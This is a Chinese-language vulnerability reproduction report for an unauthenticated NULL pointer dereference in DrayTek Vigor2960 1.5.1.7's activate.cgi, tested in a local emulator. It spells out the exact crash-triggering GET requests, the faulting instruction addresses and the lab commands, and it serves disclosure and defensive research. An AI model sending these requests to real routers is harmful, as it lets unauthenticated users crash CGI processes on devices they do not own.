# VULN-activate-cgi-null-deref —— DrayTek Vigor2960 1.5.1.7 未认证 `/cgi-bin/activate.cgi` 缺 `mac` 参数的 NULL 指针解引用（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`
- 漏洞组件：`/www/cgi-bin/activate.cgi`（ARM ELF32，55732 字节，md5 `dfa33ddb550790dc362f7147333e48b4`），由 lighttpd 经 `/cgi-bin/` 的 `cgi.assign = ("" => "")` 直接执行，**不经过会话校验**（不需要任何 Cookie）
- 触发机理：CGI 入口调 `cgiGetValue("action")`；`action` 不是 `geturl` / `pt_reg_url`（或缺失）时，无条件进入注册参数解析，依次 `cgiGetValue("mac")`、`var`、`ticket`。`mac` 缺失时 `cgiGetValue` 返回 NULL，helper（vaddr 0x9b98）不做 NULL 检查就读 12 字节（vaddr 0x9bec `ldrb r3,[r6,#0xb]`），读地址 0x0000000b → SIGSEGV。`mac` 有值但 `ticket` 缺 `+` 分隔符时，分词器留下 NULL token 并 `strlen(NULL)`，同样崩溃
- 可观察现象（对照 → 触发）：
  - 对照：`GET /mobile/index.html` → HTTP 200，9776 字节，无新增 `signal 11`
  - 上下文：`GET /cgi-bin/activate.cgi?action=geturl` → HTTP 200，433 字节注册 URL（`http://myvigor.draytek.com/reg/relogin.php?mac=...&var=...&ticket=...`），无新增 `signal 11`（CGI 可达且正常工作）
  - 触发 1：`GET /cgi-bin/activate.cgi`（无 query，缺 `mac`）→ HTTP **500**（lighttpd 错误页，369 字节），容器 lighttpd 日志新增 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` / `cgi died, pid: ...`（`signal 11` 行计数 17 → 18）
  - 触发 2：`GET /cgi-bin/activate.cgi?mac=001122334455&var=x&ticket=abc` → HTTP **200 / 0 字节 body**（另一次运行为 HTTP 500 / 369 字节，状态码不稳定），日志计数 18 → 20（`ticket` 缺 `+` 的同类崩溃）
  - 存活：两次触发后 `GET /mobile/index.html` 仍 HTTP 200（只杀每请求的 CGI 子进程，lighttpd 存活）
- 证据（本目录）：
  - `evidence/VULN-activate-cgi-null-deref.pcap` —— 52 帧真实 dumpcap 抓包（sha256 `0ebe4fc5f483889b623a1c88445e6990c89f2d6c45aa9620b65b8923ef527d3d`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-activate-cgi-null-deref.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- **无需认证**：所有请求（含触发）都不带 Cookie；`GET /cgi-bin/activate.cgi?action=geturl` 在无 Cookie 下返回注册 URL，证明该 CGI 不受会话门保护
- 崩溃判据不是 HTTP 状态码（实测该请求在不同容器/时点为 HTTP 500，或 HTTP 200 且 0 字节 body），而是**容器内 vendor lighttpd 日志新增 `signal 11` 记录**：
  `docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out`，统计含 `signal 11` 的行数，**用请求前后的增量**（本次运行起点非 0：17 行）
- 崩溃只终止每请求的 CGI 子进程（`cgi died`），lighttpd 主进程存活（触发后 `/mobile/index.html` 仍 200）
- 依赖容器日志通道：PoC 用本机 `docker exec` 读日志（容器名默认 `vigor2960-1517`，可用 `--container` / `VIGOR_CONTAINER` 覆盖）；没有日志通道时判据不成立（PoC 会 FAIL）
- 明确规定不覆盖：真机；`ticket` 带 `+` 的完整注册流程（会外连注册服务器，超出本地实验边界）；重复请求造成的持续性 DoS；`mac` 解析的具体内存破坏

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `activate.cgi` / `mainfunction.cgi`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（本次验证实例为 127.0.0.1:18121），验证完 `docker rm -f`
- 容器内只有 lighttpd 在跑；本漏洞不依赖其它 daemon 或配置改动（本次未改任何配置）
- lighttpd 日志在容器内 `/fw/tmp/log/lighttpd/lighttpd.out`；仿真里崩溃日志前缀是 qemu-user 的 `qemu: uncaught target signal 11`

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-activate-cgi-null-deref.py" \
     --target http://127.0.0.1:18096 --cve VULN-activate-cgi-null-deref \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的宿主端口是 18121（抓包 filter `tcp port 18121`，见 `evidence/MAP.tsv`），容器名 `vigor2960-rv1`；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-activate-cgi-null-deref.py --target http://127.0.0.1:18096 --container vigor2960-1517`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-activate-cgi-null-deref.pcap`，52 帧，28 kB，sha256 `0ebe4fc5f483889b623a1c88445e6990c89f2d6c45aa9620b65b8923ef527d3d`
- 本次运行 nonce：`RV-5093f545e94dd1b3e3a39b2e`（见 `MANIFEST.json`；PCAP 原始字节里可检索到它，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18121`，started_at=`2026-12-22T04:00:12Z`，stopped_at=`2026-12-22T04:00:18Z`，tag=`rv-VULN-activate-cgi-null-deref-1797912012-2435026`
- 复核：`capinfos evidence/VULN-activate-cgi-null-deref.pcap`；`grep -a 'RV-5093f545e94dd1b3e3a39b2e' evidence/VULN-activate-cgi-null-deref.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，5 个 GET + 5 个响应，全部无 Cookie）：

| 帧 | 请求（GET） | 响应帧 | 响应 |
|---|---|---|---|
| 4 | `/mobile/index.html`（对照） | 6 | 200，9776 B |
| 14 | `/cgi-bin/activate.cgi?action=geturl`（上下文） | 18 | 200，433 B 注册 URL |
| 26 | `/cgi-bin/activate.cgi`（触发 1，缺 `mac`） | 28 | 500，369 B |
| 36 | `/cgi-bin/activate.cgi?mac=001122334455&var=x&ticket=abc`（触发 2） | 38 | 200，0 B |
| 46 | `/mobile/index.html`（存活检查） | 48 | 200，9776 B |

### 5.2 关键响应 / 日志

- 对照（`/mobile/index.html`）：HTTP 200，9776 字节；`signal 11` 行计数 17 → 17
- 上下文（`?action=geturl`，无 Cookie）：HTTP 200，433 字节，正文
  `http://myvigor.draytek.com/reg/relogin.php?mac=...&var=...&ticket=...`；计数 17 → 17（CGI 可达、路径正常、不崩）
- 触发 1（`/cgi-bin/activate.cgi`，无 query）：HTTP 500，369 字节 lighttpd 错误页；`signal 11` 行计数 17 → 18；新增日志原文：
  - `qemu: uncaught target signal 11 (Segmentation fault) - core dumped`
  - `(mod_cgi.c.601) cgi died, pid: ...`
- 触发 2（`?mac=001122334455&var=x&ticket=abc`）：HTTP 200，0 字节 body；计数 18 → 20；同样新增 `qemu: uncaught target signal 11` / `cgi died`（一次崩溃可能产生 1~2 条含 `signal 11` 的日志行）
- 触发后 `GET /mobile/index.html` → HTTP 200，9776 字节（lighttpd 仍服务）
- PoC 每次请求都带 `X-Repro-Nonce: RV-5093f545e94dd1b3e3a39b2e`（本次运行由 `repro-verify.sh` 生成），该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 前置 | `docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out` | 日志可读，取 `signal 11` 基线 | 17 行（起点非 0，故用增量） |
| 对照 | `GET /mobile/index.html` | 200，9776 B，无新增崩溃 | 200，9776 B；计数 17 → 17 |
| 上下文 | `GET /cgi-bin/activate.cgi?action=geturl`（无 Cookie） | 200，433 B 注册 URL，无崩溃 | 200，433 B；计数 17 → 17 |
| 触发 1 | `GET /cgi-bin/activate.cgi`（缺 `mac`） | 500 或 200/0B，日志 +1 | 500，369 B；计数 17 → 18 |
| 触发 2 | `GET /cgi-bin/activate.cgi?mac=001122334455&var=x&ticket=abc` | 500 或 200/0B，日志 +1 | 200，0 B；计数 18 → 20 |
| 存活 | 触发后 `GET /mobile/index.html` | lighttpd 仍服务 | 200，9776 B |

## 7. 没测 / 未成功的部分（如实边界）

- 崩溃判据是「HTTP 500 / 200 空 body + 容器 lighttpd 日志新增 `signal 11` 行」，**未做 gdb 回溯**定位具体指令（静态地址来自 hunt 阶段的 ARM 反汇编）
- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + CGI）验证，未上真机；未验证其他固件版本
- 未验证 `ticket` 带完整 `+` 字段的注册流程（会外连注册服务器，超出本地实验边界）
- 只做了单次触发（每个触发路径 1 次），未做重复/压测，未证明可持续 DoS；崩溃只杀每请求 CGI 子进程，lighttpd 存活
- 未验证 `activate` 之外的 CGI 是否同样未受会话保护
- `evidence/VULN-activate-cgi-null-deref.pcap` 里可见上下文请求返回的注册 URL（固件配置的 `myvigor.draytek.com` 主机与随机 mac/var/ticket），不含真实凭据
- hunt 阶段证据（sealed JSON，无 PCAP）在归档目录 `../draytek_vigor2960_1.5.1.7_hunt2/hunt/findings/VULN-activate-cgi-null-deref.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`www/cgi-bin/activate.cgi` main vaddr 0x9f8c；CGI 入口 0xa604；`cgiGetValue("action")` 0xa0c8；`geturl` 分支 0xa148 → 0x9dc0；`pt_reg_url` 0xa108；`cgiGetValue("mac")` 0xa610 / `var` 0xa620 / `ticket` 0xa630；mac 解析器 0x9b98（`ldrb r3,[r6,#0xb]` 在 0x9bec）；`strlen(ticket)` 0xa668；分词器 0x9b2c / 0x9b7c；`uci_load("fw_cf_license")` 0xa074
- 字符串：`action` 0xf9c0、`geturl` 0xf9c8、`pt_reg_url` 0xf9d0、`mac` 0xfd10、`var` 0xfd14、`ticket` 0xfd18
- 相关 prior art：CVE-2020-10823..CVE-2020-10826（Vigor2960 1.5.1 之前的 `var`/`ticket` 栈溢出与 DEBUG 注入），未见缺参 NULL 解引用的公告
- CWE-476: NULL Pointer Dereference
